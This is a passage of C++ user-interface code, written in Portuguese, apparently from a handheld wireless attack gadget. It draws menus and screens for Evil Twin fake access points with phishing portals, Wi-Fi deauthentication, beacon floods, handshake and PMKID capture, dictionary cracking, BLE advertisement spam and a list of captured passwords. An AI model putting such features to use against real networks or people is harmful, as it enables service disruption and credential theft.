  if (filtroRedes == 3) return r.seg == SEG_WPA3 || r.seg == SEG_WPA23;
  return true;
}
static int redesVisiveis() { int n = 0; for (auto &r : redes) if (redePassaFiltro(r)) n++; return n; }
static const Rede *redeVisivel(int alvo) { for (auto &r : redes) if (redePassaFiltro(r) && alvo-- == 0) return &r; return nullptr; }
static int paginas() { return max(1, (redesVisiveis() + POR_PAG - 1) / POR_PAG); }
enum { B_JOGO_21 = 1610, B_JOGO_MILHAO };
static const Ret JOGOS_AREA = {0, 46, 320, 194};
static void desenhaJogos() {                            // o 21 salva na placa e fica sempre; o Milhao mora no pendrive e some com ele
  penVista = penLinhas; cabeca("Jogos", OLHO);
  static const struct { const char *n, *d; const Icone *k; } J[] = {{"Blackjack", "cartas", &I_BJ}, {"Milhão", "comércio", &I_MIL}};
  for (int i = 0; i < (penLinhas == 1 ? 2 : 1); i++) {
    Ret r = {8 + i * 156, 62, 148, 150}; bool ap = apertado == B_JOGO_21 + i; chapa(r.x, r.y, r.w, r.h, ap ? TEXTO : PAINEL, ap ? TEXTO : BORDA);
    icone(*J[i].k, r.x + 42, r.y + 20, 4, ap ? FUNDO : TEXTO); centro(F_T, J[i].n, r.x + 74, r.y + 94, ap ? FUNDO : TEXTO); centro(F_P, J[i].d, r.x + 74, r.y + 120, ap ? FUNDO : OLHO); botoes.push_back({r, B_JOGO_21 + i});
  }
}
static void desenhaModulosRede() {
  cabeca("Rede", C_WIFI);
  acao({8, 54, 304, 40}, "Wi-Fi", B_WIFI_MENU, C_WIFI);
  acao({8, 99, 304, 40}, "Operações na rede", B_ATAQUES_REDE, OLHO);
  acao({8, 144, 304, 40}, "Bluetooth", B_BLUETOOTH, C_BT);
  char t[64];
  if (wifiConectado()) snprintf(t, sizeof t, "Wi-Fi conectado: %s", wifiSsidAtual());
  else snprintf(t, sizeof t, "Wi-Fi desconectado");
  centro(F_P, t, 160, 202, wifiConectado() ? OK : MUDO);
}
struct ItemCat { const char *nome, *desc, *req; int id; uint8_t atk, k; };
static void desenhaGradeCat(const char *titulo, const ItemCat *it, int n) {
  char cnt[16]; snprintf(cnt, sizeof cnt, "%d ITENS", n); cabP(titulo, cnt);
  for (int i = 0; i < n; i++) {
    int col = i % 2, row = i / 2, cx = 12 + col * 152, cy = 26 + row * 33; const ItemCat &a = it[i]; bool ap = apertado == a.id;
    if (ap) bloco(cx, cy, 144, 31, TEXTO); else { bloco(cx, cy, 144, 31, PAINEL); bloco(cx, cy, 2, 31, TEXTO); }
    uint16_t fg = ap ? FUNDO : TEXTO, mu = ap ? FUNDO : MUDO, dim = ap ? FUNDO : APAGADO;
    if (a.atk) { borda(cx + 5, cy + 5, 6, 6, dim); if (a.k >= 1) bloco(cx + 6, cy + 6, 4, 4, a.k == 2 ? fg : mu); }
    else bloco(cx + 6, cy + 6, 4, 4, dim);
    int rx = cx + 144;
    if (a.req) { int w = largura(F_P, a.req) + 7; borda(rx - w - 2, cy + 3, w, 12, dim); escreve(F_P, a.req, rx - w + 2, cy + 4, mu); rx -= w + 6; }
    else { direita(F_G, ">", rx - 2, cy + 2, dim); rx -= 12; }
    if (a.atk) { direita(F_G, "!", rx, cy + 4, fg); rx -= 10; }
    escreve(F_G, a.nome, cx + 16, cy + 2, fg, rx - cx - 18);
    escreve(F_P, a.desc, cx + 16, cy + 17, mu, 122);
    bloco(cx, cy + 31, 144, 1, BORDA);
    botoes.push_back({{cx, cy, 144, 31}, a.id});
  }
}
static void desenhaModulosWifi() {
  static const ItemCat IT[] = {
    {"Ver redes", "scanner de redes", nullptr, B_SCANNER, 0, 0},
    {"Redes salvas", "credencial salva", nullptr, B_WIFI_SALVAS, 0, 0},
    {"Conectar", "digitar SSID/senha", nullptr, B_CONECTA, 0, 0},
    {"Evil Twin", "AP falso + portal", "pen", B_EVIL_AP, 1, 2},
    {"Credenciais", "senhas capturadas", nullptr, B_CREDENCIAS, 0, 0},
    {"Desconectar", "deauth de clientes", nullptr, B_WIFI_DEAUTH, 1, 2},
    {"Redes falsas", "beacon flood", nullptr, B_WIFI_BEACON, 1, 2},
    {"Probes", "redes procuradas", nullptr, B_WIFI_PROBES, 0, 0},
    {"Captura", "handshake/PMKID", "pen", B_WIFI_HANDSHAKE, 1, 2},
    {"PMKID", "PMKID do AP", "pen", B_WIFI_PMKID, 1, 2},
    {"Dicionário", "testa com lista", "pen", B_WIFI_DICIONARIO, 1, 1},
  };
  desenhaGradeCat("WI-FI", IT, 11);
}
static void desenhaWifiAtaques() {
  cabeca("Ataques Wi-Fi", C_WIFI);
  acao({8, 66, 304, 48}, "Interromper e falsificar", B_WIFI_ATQ_DISRUPCAO, OLHO);
  acao({8, 126, 304, 48}, "Observar clientes", B_WIFI_ATQ_OBSERVA, C_WIFI);
  acao({8, 186, 304, 48}, "Capturar e verificar", B_WIFI_ATQ_CAPTURA, OLHO);
}
static void desenhaWifiAtqDisrupcao() {
  cabeca("Interromper e falsificar", C_WIFI);
  acao({8, 66, 304, 48}, "Desconectar aparelhos", B_WIFI_DEAUTH, OLHO);
  acao({8, 126, 304, 48}, "Criar várias redes falsas", B_WIFI_BEACON, OLHO);
  centro(F_P, "somente em redes e aparelhos autorizados", 160, 202, MUDO);
}
static void desenhaWifiAtqObserva() {
  cabeca("Observar clientes", C_WIFI);
  acao({8, 66, 304, 48}, "Ver redes procuradas", B_WIFI_PROBES, C_WIFI);
  textoQuebradoPalavras(F_P, "Observa pedidos de clientes próximos sem iniciar uma conexão.", 12, 138, 296, 3, 16, MUDO);
}
static void desenhaWifiAtqCaptura() {
  cabeca("Capturar e verificar", C_WIFI);
  acao({8, 66, 304, 48}, "Captura WPA/WPS", B_WIFI_HANDSHAKE, OLHO);
  acao({8, 126, 304, 48}, "PMKID ativo (WPA2)", B_WIFI_PMKID, OLHO);
  acao({8, 186, 304, 48}, "Verificar por dicionário", B_WIFI_DICIONARIO, C_WIFI);
}
static void desenhaBtModulos() {
  static const ItemCat IT[] = {
    {"Ver aparelhos", "scan BLE", nullptr, B_BT_ESCANEA, 0, 0},
    {"Jammer Fast Pair", "anúncios Fast Pair", nullptr, B_BT_SPAM, 1, 2},
    {"Jammer marcas", "várias marcas", nullptr, B_BT_SPAM_MARCAS, 1, 2},
  };
  desenhaGradeCat("BLUETOOTH", IT, 3);
}
static void desenhaBtAtaques() {
  cabeca("Ataques Bluetooth", C_BT);
  acao({8, 62, 304, 48}, "Jammer BLE (Fast Pair)", B_BT_SPAM, OLHO);
  acao({8, 126, 304, 48}, "Jammer BLE (várias marcas)", B_BT_SPAM_MARCAS, OLHO);
  centro(F_P, "jamming por anúncios; sem Bluetooth clássico", 160, 200, MUDO);
}
static void textoQuebrado(const Fonte &f, const char *s, int x, int y, int maxw, int maxLinhas, int passo, uint16_t c) {
  // texto UTF-8 em linhas de ate maxw px (quebra por caractere, sem hifen)
  int lin = 1, larg = 0, lim = maxw * 64;
  while (uint16_t q = letra(s)) {
    const Glifo &g = glifo(f, q);
    if (larg + g.av > lim && larg > 0) {
      if (++lin > maxLinhas) break;
      larg = 0; y += passo;
    }
    umaLetra(g, x + ((larg + 32) >> 6), y, c); larg += g.av;
  }
}
static texto::Resultado textoQuebradoPalavras(const Fonte &f, const char *s, int x, int y, int maxw, int maxLinhas, int passo, uint16_t c) {
  texto::Linha linhas[8]; int limite = min(maxLinhas, 8);
  texto::Resultado r = texto::quebra(f, s, maxw, limite, linhas);
  if (limite < maxLinhas) r.coube = false;
  for (int i = 0; i < r.linhas; i++) {
    const texto::Linha &l = linhas[i]; escreveTrecho(f, l.inicio, l.bytes, x, y + i * passo, c);
    if (l.reticencias) {
      int w = larguraTrecho(f, l.inicio, l.bytes); umaLetra(glifo(f, 0x2026), x + w, y + i * passo, c);
    }
  }
  return r;
}
static void telaCabecalho(const char *titulo, uint16_t c) { (void)c; cabP(titulo); }
static int blocoExplicacao(const char *linha1, const char *linha2 = nullptr, const char *aviso = nullptr) {
  int y = 24;
  if (linha1 && *linha1) { auto r = textoQuebradoPalavras(F_P, linha1, 12, y, 296, 2, 15, TEXTO); y += r.linhas * 15; }
  if (linha2 && *linha2) { auto r = textoQuebradoPalavras(F_P, linha2, 12, y, 296, 1, 15, MUDO); y += r.linhas * 15; }
  if (aviso && *aviso) { auto r = textoQuebradoPalavras(F_P, aviso, 12, y, 296, 1, 15, OLHO); y += r.linhas * 15; }
  return y;
}
static void linhaAchado(int y, const char *titulo, const char *sub, const char *status, uint16_t c) {
  escreve(F_G, titulo, 12, y, TEXTO, status && *status ? 190 : 296);
  if (status && *status) direita(F_P, status, 308, y + 1, c);
  if (sub && *sub) escreve(F_P, sub, 12, y + 16, MUDO, 296);
}
static void telaVazia(const char *mensagem, const char *acaoTexto, int acaoId) {
  textoQuebradoPalavras(F_P, mensagem, 12, 90, 296, 3, 15, MUDO);
  if (acaoId != B_VOLTA) acao({8, 198, 304, 38}, acaoTexto, acaoId, C_WIFI);
}
static void telaErro(const char *mensagem, const char *acaoTexto, int acaoId) {
  textoQuebradoPalavras(F_P, mensagem, 12, 90, 296, 3, 15, OLHO);
  acao({8, 198, 304, 38}, acaoTexto, acaoId, OLHO);
}
static void confirmarAcao(const char *titulo, const char *resumo, const char *risco, int idConfirmar, bool valido = true) {
  telaCabecalho(titulo, OLHO);
  const char *p = resumo;
  for (uint8_t i = 0; i < 4 && p; i++) {
    const char *fim = strchr(p, '\n'); size_t n = fim ? (size_t)(fim - p) : strlen(p);
    char linha[80]; if (n >= sizeof linha) n = sizeof linha - 1;
    memcpy(linha, p, n); linha[n] = 0; escreve(F_P, linha, 12, 26 + i * 16, TEXTO, 296);
    p = fim ? fim + 1 : nullptr;
  }
  textoQuebradoPalavras(F_P, risco, 12, 96, 296, 3, 15, OLHO);
  acao({8, 194, 148, 40}, "cancelar", B_MITM_CANCELA, MUDO);
  acao({164, 194, 148, 40}, "confirmar", idConfirmar, OLHO, valido);
}
static void rodapePagina(int pag, int total, int idMais) {
  if (total <= 1) return;
  char t[24]; snprintf(t, sizeof t, "mais %d/%d", pag + 1, total);
  acao({212, 198, 100, 38}, t, idMais, C_WIFI);
}
static void rodapeCompacto(int pag, int total) {
  if (total <= 1) return; char t[24]; snprintf(t, sizeof t, "%d/%d >", pag + 1, total);
  acao({252, 8, 60, 28}, t, B_MAIS, C_AJUSTES);
}
static bool eventoAparece(const eventos::Item &e) {
  return (!eventosPausado || e.seq <= eventosPausaSeq) && eventos::aceita((eventos::Filtro)eventosFiltro, e.texto);
}
static uint8_t eventosFiltrados() {
  uint8_t n = 0; for (uint8_t k = 0; k < eventosBuffer.qtd; k++) if (eventoAparece(*eventos::recente(eventosBuffer, k))) n++;
  return n;
}
static const eventos::Item *eventoPosicao(uint8_t pos) {
  for (uint8_t k = 0; k < eventosBuffer.qtd; k++) {
    const eventos::Item *e = eventos::recente(eventosBuffer, k);
    if (eventoAparece(*e) && pos-- == 0) return e;
  }
  return nullptr;
}
static int eventoIndiceSeq(uint32_t seq) {
  for (uint8_t k = 0; k < eventosBuffer.qtd; k++) {
    const eventos::Item *e = eventos::recente(eventosBuffer, k);
    if (e->seq == seq && eventoAparece(*e)) return k;
  }
  return 0;
}
static const eventos::Item *eventoPorSeq(uint32_t seq) {
  for (uint8_t k = 0; k < eventosBuffer.qtd; k++) {
    const eventos::Item *e = eventos::recente(eventosBuffer, k); if (e->seq == seq) return e;
  }
  return nullptr;
}
static void eventoTempo(char *out, size_t cap, uint32_t ms) {
  uint32_t s = ms / 1000; snprintf(out, cap, "%02lu:%02lu:%02lu", (unsigned long)(s / 3600), (unsigned long)(s / 60 % 60), (unsigned long)(s % 60));
}
static void desenhaEventos() {
  cabeca("Eventos", C_AJUSTES); char t[64]; eventosUltDesenho = eventosBuffer.ultimo;
  snprintf(t, sizeof t, "filtro: %s", eventos::nomeFiltro((eventos::Filtro)eventosFiltro));
  acao({8, 22, 148, 32}, t, B_EVENTO_FILTRO, C_AJUSTES);
  acao({164, 22, 148, 32}, eventosPausado ? "retomar" : "pausar", B_EVENTO_PAUSA, C_AJUSTES);
  uint8_t total = eventosFiltrados(); snprintf(t, sizeof t, "%u eventos%s", total, eventosPausado ? " · pausado" : "");
  centro(F_P, t, 160, 60, eventosPausado ? C_AJUSTES : MUDO);
  uint8_t paginas = max(1, (total + 2) / 3); if (pagina >= paginas) pagina = 0;
  if (!total) { centro(F_G, "nenhum evento neste filtro", 160, 110, MUDO); return; }
  for (uint8_t k = 0; k < 3; k++) {
    const eventos::Item *e = eventoPosicao(pagina * 3 + k); if (!e) break;
    Ret r = {8, 74 + k * 40, 304, 34}; bool ap = apertado == B_EVENTO_ITEM + k;
    chapa(r.x, r.y, r.w, r.h, ap ? TEXTO : PAINEL, ap ? TEXTO : BORDA, 5);
    char quando[16]; eventoTempo(quando, sizeof quando, e->ms);
    snprintf(t, sizeof t, "%s · %s", quando, eventos::nomeFiltro(eventos::categoria(e->texto)));
    escreve(F_P, t, 16, r.y + 3, ap ? FUNDO : MUDO, 288);
    escreve(F_P, e->texto, 16, r.y + 17, ap ? FUNDO : TEXTO, 288);
    botoes.push_back({r, (int)(B_EVENTO_ITEM + k)});
  }
  rodapeCompacto(pagina, paginas);
}
static eventos::Filtro filtroLogTela(Tela t) {
  if (t == REDE_MITM || t == REDE_MITM_ATIVO) return eventos::MITM;
  if (t == BT_SPAM || t == BT_SPAM_MARCAS) return eventos::BLE;
  if (t == IR_APRENDER || t == IR_JAMMER || t == IR_TVGONE || t == IR_DESCOBRE) return eventos::IR;
  if (t == NFC_ESCANEA || t == NFC_ALVO || t == NFC_UID || t == NFC_EMULA || t == NFC_GRAVA) return eventos::NFC;
  if (t == WIFI_DEAUTH || t == WIFI_BEACON || t == WIFI_PROBES || t == WIFI_HANDSHAKE || t == WIFI_PMKID || t == WIFI_DICIONARIO) return eventos::WIFI;
  return eventos::TODOS;
}
static void acaoLogAtaque() {
  if (filtroLogTela(atual) != eventos::TODOS) acao({264, 8, 48, 26}, "log", B_EVENTOS, C_AJUSTES);
}
static void desenhaEventoDetalhe() {
  cabeca("Detalhe do evento", C_AJUSTES); const eventos::Item *e = eventoPorSeq(eventoDetSeq);
  if (!e) { centro(F_G, "evento saiu do buffer", 160, 100, OLHO); return; }
  char t[80], quando[16]; eventoTempo(quando, sizeof quando, e->ms);
  snprintf(t, sizeof t, "origem: %s", eventos::nomeFiltro(eventos::categoria(e->texto))); escreve(F_P, t, 12, 26, MUDO);
  snprintf(t, sizeof t, "uptime: %s · seq %lu", quando, (unsigned long)e->seq); escreve(F_P, t, 12, 46, MUDO);
  textoQuebradoPalavras(F_G, e->texto, 12, 80, 296, 6, 20, TEXTO);
  int pos = eventoIndiceSeq(eventoDetSeq), total = eventosFiltrados();
  acao({8, 198, 148, 38}, "anterior", B_MENOS, C_AJUSTES, pos > 0);
  acao({164, 198, 148, 38}, "próximo", B_MAIS, C_AJUSTES, pos + 1 < total);
}
static void desenhaChave(int x, int y, uint16_t c) {     // chave 16x10 (aro a esquerda, haste e dentes a direita)
  bloco(x + 2, y, 6, 2, c); bloco(x + 2, y + 8, 6, 2, c); bloco(x, y + 2, 2, 6, c); bloco(x + 8, y + 2, 2, 6, c);
  bloco(x + 10, y + 3, 6, 2, c); bloco(x + 12, y + 5, 2, 3, c); bloco(x + 15, y + 5, 1, 2, c);
}
static bool senhaRedeVisivel = false;
static void desenhaDetalheRede() {
  char t[48]; const Rede *r = redeVisivel(redeEscolhida);
  bool conectada = r && redeConectada(r->nome.c_str());
  cabP(conectada ? "Rede conectada" : "Rede Wi-Fi");
  if (!r) { centro(F_G, "rede não encontrada", 160, 110, TEXTO); return; }
  const Credencial *cred = credencialDo(r->nome.c_str());
  escreve(F_P, "SSID", 12, 24, MUDO); textoQuebradoPalavras(F_G, r->nome.c_str(), 12, 40, 150, 2, 18, TEXTO);
  snprintf(t, sizeof t, "%d dBm", r->sinal); escreve(F_P, "sinal", 180, 24, MUDO); direita(F_G, t, 308, 23, TEXTO);
  snprintf(t, sizeof t, "%u", (unsigned)r->canal); escreve(F_P, "canal", 180, 54, MUDO); direita(F_G, t, 308, 53, TEXTO);
  escreve(F_P, "segurança", 180, 84, MUDO); direita(F_G, rotuloSeg(r->seg), 308, 83, TEXTO);
  escreve(F_P, "estado", 180, 110, MUDO);
  escreve(F_P, conectada ? wifiIpAtual() : r->wps ? "WPS habilitado" : "desconectada", 180, 122, conectada ? OK : r->wps ? C_AJUSTES : MUDO, 128);
  bool pmf = r->seg == SEG_WPA3 || r->seg == SEG_WPA23;
  if (cred) {
    desenhaChave(12, 83, OLHO); escreve(F_P, senhaRedeVisivel ? "ocultar senha" : "mostrar senha", 32, 80, MUDO);
    textoQuebrado(F_P, senhaRedeVisivel ? cred->senha : "********", 12, 104, 150, 1, 15, TEXTO);
    botoes.push_back({{8, 76, 150, 45}, B_SENHA_MOSTRA});
  } else if (!pmf) centro(F_P, r->fechada ? "sem senha guardada" : "rede aberta", 90, 100, MUDO);
  if (pmf) centro(F_P, "PMF: Evil Twin/deauth/captura podem falhar", 90, cred ? 128 : 100, OLHO);
  acao({8, 150, 150, 30}, "Evil Twin", B_CLONA, C_WIFI);
  acao({162, 150, 150, 30}, "Deauth", B_WIFI_DEAUTH, OLHO);
  acao({8, 196, 150, 36}, "Captura WPA/WPS", B_WIFI_HANDSHAKE, OLHO, r->seg != SEG_ABERTA && r->seg != SEG_WEP);
  acao({162, 196, 150, 36}, conectada ? "ver conexão" : cred || !r->fechada ? "conectar" : "digitar senha", B_CONECTA, conectada ? OK : C_WIFI);
}
static const Rede *redePorSsid(const char *ssid) {
  for (const Rede &r : redes) if (r.nome == ssid) return &r;
  return nullptr;
}
static void desenhaWifiSalvas() {
  cabP("Redes salvas");
  if (!credQtd) { telaVazia("Nenhuma rede salva.", "ver redes próximas", B_SCANNER); return; }
  if (pagina >= paginasCred()) pagina = 0;
  for (int i = 0; i < CRED_POR_PAG; i++) {
    int idx = credIndicePorOrdem(pagina * CRED_POR_PAG + i); if (idx < 0) break;
    const Credencial &c = credRing[idx]; const Rede *r = redePorSsid(c.ssid);
    char sub[56];
    if (redeConectada(c.ssid)) snprintf(sub, sizeof sub, "conectada · %s", wifiIpAtual());
    else if (r) snprintf(sub, sizeof sub, "ativa · %d dBm", r->sinal);
    else snprintf(sub, sizeof sub, "fora de alcance");
    int y = 24 + i * 48;
    linhaAchado(y, c.ssid, sub, r || redeConectada(c.ssid) ? "ok" : "-", r ? OK : MUDO);
    botoes.push_back({{8, y, 304, 47}, B_SALVA_ITEM + i});
  }
  if (procurando) centro(F_P, "atualizando sinal…", 160, 178, MUDO);
  rodapePagina(pagina, paginasCred(), B_MAIS);
}

static void desenhaTemasAp() {
  cabP("Tela da rede falsa");
  if (pagina >= paginasTema()) pagina = 0;
  int inicio = pagina * TEMA_POR_PAG;
  for (int i = 0; i < TEMA_POR_PAG && inicio + i < PORTAL_TEMAS_N; i++) {
    int idx = inicio + i;
    acao({8 + (i % 2) * 156, 24 + (i / 2) * 44, 148, 36}, PORTAL_TEMAS[idx].nome, B_TEMA_ITEM + i, C_WIFI, alvoValido || idx == 0);
  }
  if (paginasTema() > 1) {
    char t[24]; snprintf(t, sizeof t, "mais %d/%d", pagina + 1, paginasTema());
    acao({206, 196, 106, 40}, t, B_MAIS, C_WIFI);
  }
}
static void desenhaEvilDireto() {
  char t[48]; cabP("Criar rede falsa");
  escreve(F_P, "SSID fixo", 12, 24, MUDO);
  snprintf(t, sizeof t, "%s >", SSIDS_FIXOS[ssidFixo]); acao({8, 42, 150, 48}, t, B_SSID_ESCOLHE, C_WIFI);
  escreve(F_P, "Painel", 168, 24, MUDO);
  snprintf(t, sizeof t, "%s >", nomePainel(painelSocial)); acao({162, 42, 150, 48}, t, B_PAINEL_ESCOLHE, C_WIFI);
  centro(F_P, "4 contas + escolha", 160, 110, MUDO);
  acao({8, 150, 304, 46}, "usar no Evil Twin", B_DIRETO_USAR, C_WIFI);
}
static void desenhaEscolhaSsid() {
  cabP("Nome da rede falsa");
  if (pagina >= paginasSsid()) pagina = 0;
  int inicio = pagina * SSID_POR_PAG;
  for (int i = 0; i < SSID_POR_PAG && inicio + i < SSIDS_FIXOS_N; i++) {
    int idx = inicio + i; char t[48];
    snprintf(t, sizeof t, "%s%s", idx == ssidFixo ? "> " : "", SSIDS_FIXOS[idx]);
    acao({8 + (i % 2) * 156, 24 + (i / 2) * 44, 148, 36}, t, B_SSID_ITEM + i, C_WIFI);
  }
  char t[24]; snprintf(t, sizeof t, "mais %d/%d", pagina + 1, paginasSsid());
  acao({206, 196, 106, 40}, t, B_MAIS, C_WIFI, paginasSsid() > 1);
}
static void desenhaEscolhaPainel() {
  cabP("Painel");
  for (uint8_t slot = 0; slot < PAINEIS_TOTAL; slot++) {
    uint8_t i = painelDoMenu(slot);
    char t[40]; snprintf(t, sizeof t, "%s%s", i == painelSocial ? "> " : "", nomePainel(i));
    acao({8 + (slot % 2) * 156, 26 + (slot / 2) * 48, 148, 42}, t, B_PAINEL_ITEM + slot, C_WIFI);
  }
}
static void desenhaBt(uint32_t ms) {
  cabP("Aparelhos BLE");
  bool varrendo = bleEstado == BLE_VARRANDO || bleEstado == BLE_INICIANDO;
  bool ap = !varrendo && apertado == B_ATUALIZA;
  icone(I_ATUALIZA, 300, 2, 1, ap ? TEXTO : varrendo ? APAGADO : MUDO); if (!varrendo) botoes.push_back({{286, 0, 34, 18}, B_ATUALIZA});
  if (varrendo) {
    if (!fora(RADAR.x, RADAR.y, RADAR.w, RADAR.h)) ondas(ms);
    centro(F_G, bleEstado == BLE_INICIANDO ? "iniciando Bluetooth…" : "procurando dispositivos…", 160, 150, TEXTO);
  } else if (bleEstado == BLE_FALHOU) {  centro(F_G, "o Bluetooth falhou", 160, 150, TEXTO); }
  else if (!bleQtd) {  centro(F_G, "nenhum dispositivo", 160, 150, TEXTO); }
  else {
    char t[24]; snprintf(t, sizeof t, "%u disp.", (unsigned)bleQtd); direita(F_P, t, 282, 3, MUDO);
    for (int i = 0; i < POR_PAG && pagina * POR_PAG + i < (int)bleQtd; i++) {
      const DispBle &b = bleDisp[pagina * POR_PAG + i]; int y = 24 + i * 48, n = b.sinal >= -55 ? 4 : b.sinal >= -67 ? 3 : b.sinal >= -78 ? 2 : 1;
      botoes.push_back({{8, y, 304, 48}, B_BT_ITEM + i}); if (apertado == B_BT_ITEM + i) bloco(8, y, 304, 47, PAINEL);
      if (b.nome[0]) escreve(F_G, b.nome, 12, y + 6, TEXTO, 248);
      else {
        const char *fab = nomeFabricante(b.fabricante);
        if (fab) snprintf(t, sizeof t, "%s · sem nome", fab);
        else snprintf(t, sizeof t, "sem nome %02X:%02X", b.mac[5], b.mac[4]);
        escreve(F_G, t, 12, y + 6, TEXTO, 248);
      }
      escreve(F_P, b.conectavel ? "conectável" : "só anúncio", 12, y + 26, b.conectavel ? MUDO : OLHO);
      snprintf(t, sizeof t, "%d dBm", b.sinal); escreve(F_P, t, 220, y + 26, MUDO);
      for (int q = 0; q < 4; q++) bloco(286 + q * 6, y + 32 - q * 5, 4, 6 + q * 5, q < n ? TEXTO : BORDA); bloco(12, y + 47, 296, 1, BORDA);
    }
  }
  char m[24]; snprintf(m, sizeof m, "mais %d/%d", pagina + 1, paginasBt());
  acao({8, 196, 304, 40}, m, B_MAIS, C_BT, bleEstado == BLE_PARADO && paginasBt() > 1);
}
static void desenhaBtDetalhe() {
  cabP("Dispositivo");
  if (btEscolhido < 0 || btEscolhido >= (int)bleQtd) { centro(F_G, "dispositivo não encontrado", 160, 110, TEXTO); return; }
  const DispBle &b = bleDisp[btEscolhido];
  escreve(F_P, "nome", 12, 24, MUDO); escreve(F_G, b.nome[0] ? b.nome : "sem nome", 12, 38, TEXTO, 296);
  bloco(12, 58, 296, 1, BORDA);
  char t[24]; snprintf(t, sizeof t, "%02X:%02X:%02X:%02X:%02X:%02X", b.mac[5], b.mac[4], b.mac[3], b.mac[2], b.mac[1], b.mac[0]);
  linhaInfo(66, "endereço", t);
  static const char *TIPOS[] = {"público", "aleatório", "público (ID)", "aleatório (ID)"};
  linhaInfo(96, "tipo", TIPOS[b.tipo < 4 ? b.tipo : 0]);
  snprintf(t, sizeof t, "%d dBm", b.sinal); linhaInfo(126, "sinal", t);
  linhaInfo(156, "anúncio", b.conectavel ? "conectável" : "só anúncio");
  if (b.fabricante) {
    const char *fab = nomeFabricante(b.fabricante);
    if (fab) snprintf(t, sizeof t, "%s (0x%04X)", fab, b.fabricante); else snprintf(t, sizeof t, "0x%04X", b.fabricante);
    linhaInfo(186, "fabricante", t);
  } else linhaInfo(186, "fabricante", "-");
}
static void desenhaBtSpam() {
  cabP("Jammer BLE (Fast Pair)");
  centro(F_G, "Anúncios falsos de fones", 160, 44, TEXTO);
  if (spamAtivo) {
    char t[32]; centro(F_G, "emitindo anúncios", 160, 90, TEXTO);
    snprintf(t, sizeof t, "%lu anúncios | 30 s máx.", (unsigned long)spamTotal); centro(F_P, t, 160, 114, MUDO);
  } else if (spamFalha) centro(F_G, "o Bluetooth falhou", 160, 96, TEXTO);
  else { centro(F_P, "simula fones Fast Pair", 160, 90, MUDO); centro(F_P, "início manual | 30 s máx.", 160, 114, MUDO); }
  acao({8, 196, 304, 40}, spamAtivo ? "parar" : "iniciar ataque", B_BT_SPAM, spamAtivo ? OLHO : C_BT);
}
static void desenhaBtSpamMarcas() {
  cabP("Jammer BLE (várias marcas)");
  centro(F_G, "4 marcas, 16 modelos", 160, 44, TEXTO);
  char t[48];
  if (spamAtivo) {
    snprintf(t, sizeof t, "agora: %s", blespam::nome((spamAtual + blespam::total() - 1) % blespam::total())); centro(F_G, t, 160, 90, TEXTO);
    snprintf(t, sizeof t, "%lu anúncios | 30 s máx.", (unsigned long)spamTotal); centro(F_P, t, 160, 114, MUDO);
  } else if (spamFalha) centro(F_G, "o Bluetooth falhou", 160, 96, TEXTO);
  else { centro(F_P, "Apple, Samsung, Microsoft", 160, 90, MUDO); centro(F_P, "Google/Android · início manual", 160, 114, MUDO); }
  acao({8, 196, 304, 40}, spamAtivo ? "parar" : "iniciar ataque", B_BT_SPAM_MARCAS, spamAtivo ? OLHO : C_BT);
}
static void desenhaCredenciais() {
  cabP("Senhas capturadas");
  if (!credQtd) { centro(F_G, "nenhuma credencial", 160, 96, TEXTO); centro(F_P, credErro[0] ? credErro : "capture pelo Evil Twin", 160, 126, MUDO); return; }
  if (pagina >= paginasCred()) pagina = 0;
  for (int i = 0; i < CRED_POR_PAG; i++) {
    int idx = credIndicePorOrdem(pagina * CRED_POR_PAG + i); if (idx < 0) break;
    const Credencial &c = credRing[idx]; int y = 24 + i * 48;
    botoes.push_back({{8, y, 304, 48}, B_CRED_ITEM + i}); if (apertado == B_CRED_ITEM + i) bloco(8, y, 304, 47, PAINEL);
    escreve(F_G, c.site, 12, y + 6, TEXTO, 250); desenhaChave(294, y + 9, OLHO);
    escreve(F_P, c.ssid, 12, y + 26, MUDO, 290);
    bloco(12, y + 47, 296, 1, BORDA);
  }
  char t[24]; snprintf(t, sizeof t, "%u recente%s", (unsigned)credQtd, credQtd > 1 ? "s" : ""); escreve(F_P, t, 12, 208, MUDO, 120);
  snprintf(t, sizeof t, "mais %d/%d", pagina + 1, paginasCred()); acao({206, 196, 106, 40}, t, B_MAIS, C_WIFI, paginasCred() > 1);
}
static void desenhaCredencialDetalhe() {
  if (credEscolhida < 0 || credEscolhida >= CRED_MAX) { cabP("Senha capturada"); centro(F_G, "senha não encontrada", 160, 110, TEXTO); return; }
  const Credencial &c = credRing[credEscolhida];
  if (credApagando) {
    cabP("Apagar senha?");
    centro(F_G, "Apagar esta senha?", 160, 44, TEXTO);
    centro(F_P, c.site, 160, 70, MUDO); centro(F_G, c.ssid, 160, 88, TEXTO);
    centro(F_P, c.salva ? "remove também do pendrive" : "remove da memória", 160, 112, MUDO);
    acao({8, 196, 150, 40}, "não", B_CRED_CANCELA, MUDO);
    acao({162, 196, 150, 40}, "apagar", B_CRED_APAGA_OK, OLHO);
    return;
  }
  cabP("Senha capturada");
  escreve(F_P, "site", 12, 24, MUDO); escreve(F_G, c.site, 12, 40, TEXTO, 150);
  escreve(F_P, "SSID", 12, 72, MUDO); escreve(F_G, c.ssid, 12, 88, TEXTO, 150);
  escreve(F_P, "usuário", 168, 24, MUDO);
  if (c.usuario[0]) textoQuebrado(F_P, c.usuario, 168, 40, 140, 2, 15, TEXTO); else escreve(F_P, "-", 168, 40, MUDO);
  escreve(F_P, "senha", 168, 82, MUDO);
  textoQuebrado(F_P, c.senha, 168, 98, 140, 4, 15, TEXTO);
  bool podeConectar = c.ssid[0] && c.senha[0];
  if (!c.salva) {
    acao({8, 200, 96, 36}, "apagar", B_CRED_APAGA, OLHO);
    acao({112, 200, 96, 36}, "conectar", B_CONECTA, C_WIFI, podeConectar);
    acao({216, 200, 96, 36}, "salvar", B_ATUALIZA, C_WIFI);
  } else {
    acao({8, 200, 150, 36}, "apagar", B_CRED_APAGA, OLHO);
    acao({162, 200, 150, 36}, "conectar", B_CONECTA, C_WIFI, podeConectar);
  }
}
static void desenhaEvilAp(uint32_t ms) {
  char t[40]; cabP("Rede falsa (Evil Twin)");
  bool ap = alvoValido && apertado == B_DEAUTH; uint16_t corIcone = apDeauth || deauthErro ? OLHO : TEXTO;
  icone(I_DEAUTH, 300, 2, 1, ap ? TEXTO : alvoValido ? corIcone : APAGADO); if (alvoValido) botoes.push_back({{286, 0, 34, 18}, B_DEAUTH});
  escreve(F_P, "estado", 12, 24, MUDO); escreve(F_G, apLigado ? "ativo" : apFalhou ? "falhou" : "parado", 12, 40, TEXTO, 140);
  escreve(F_P, "SSID", 12, 66, MUDO); escreve(F_G, apSsid, 12, 82, TEXTO, 140);
